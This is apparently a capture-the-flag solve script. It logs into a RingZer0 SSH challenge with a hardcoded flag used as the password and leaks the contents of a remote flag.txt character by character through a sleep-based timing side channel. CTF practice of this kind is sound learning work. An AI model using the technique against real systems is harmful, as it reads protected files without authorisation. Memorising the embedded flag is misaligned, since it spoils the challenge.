#!/usr/bin/env python3
import os
import string
import time

import paramiko


HOST = "challenges.ringzer0ctf.com"
PORT = 10220
USER = "level3"
PASSWORD = "FLAG-a78i8TFD60z3825292rJ9JK12gIyVI5P"
ALPHABET = string.ascii_uppercase + string.ascii_lowercase + string.digits + "-_{}"
PREFIX = "FLAG-"
TOTAL_LEN = 37
UNIT = 0.16


def read_some(chan, timeout=0.5):
    end = time.time() + timeout
    chunks = []
    while time.time() < end:
        while chan.recv_ready():
            chunks.append(chan.recv(8192).decode("utf-8", "replace"))
            end = time.time() + 0.15
        time.sleep(0.03)
    return "".join(chunks)


def timed_char(pos):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        port=PORT,
        username=USER,
        password=PASSWORD,
        look_for_keys=False,
        allow_agent=False,
        timeout=20,
        auth_timeout=20,
        banner_timeout=20,
    )
    chan = client.invoke_shell(term="vt100", width=180, height=60)
    read_some(chan, 1.2)
    chan.send("python\n")
    read_some(chan, 0.25)
    code = """
import time
a=%r
f=open('/home/level3/flag.txt').read().strip()
i=a.index(f[%d])
time.sleep(i*%r)
raise SystemExit
""" % (ALPHABET, pos, UNIT)
    t0 = time.monotonic()
    chan.send(code + "\n")
    seen = ""
    deadline = time.monotonic() + len(ALPHABET) * UNIT + 4
    while time.monotonic() < deadline:
        seen += read_some(chan, 0.25)
        if "Command executed" in seen or "Your input:" in seen:
            break
    elapsed = time.monotonic() - t0
    chan.close()
    client.close()
    idx = int(round(elapsed / UNIT))
    idx = max(0, min(len(ALPHABET) - 1, idx))
    return ALPHABET[idx], elapsed, idx


def main():
    nonce = os.environ.get("NONCE", "manual")
    chars = list(PREFIX + "?" * (TOTAL_LEN - len(PREFIX)))
    print("NONCE=%s" % nonce, flush=True)
    print("ALPHABET=%s UNIT=%.3f" % (ALPHABET, UNIT), flush=True)
    for pos in range(len(PREFIX), TOTAL_LEN):
        ch, elapsed, idx = timed_char(pos)
        chars[pos] = ch
        print("POS=%02d ELAPSED=%.3f IDX=%02d CH=%s FLAG_SO_FAR=%s" % (pos, elapsed, idx, ch, "".join(chars)), flush=True)
    print("FINAL_FLAG=%s" % "".join(chars), flush=True)


if __name__ == "__main__":
    main()
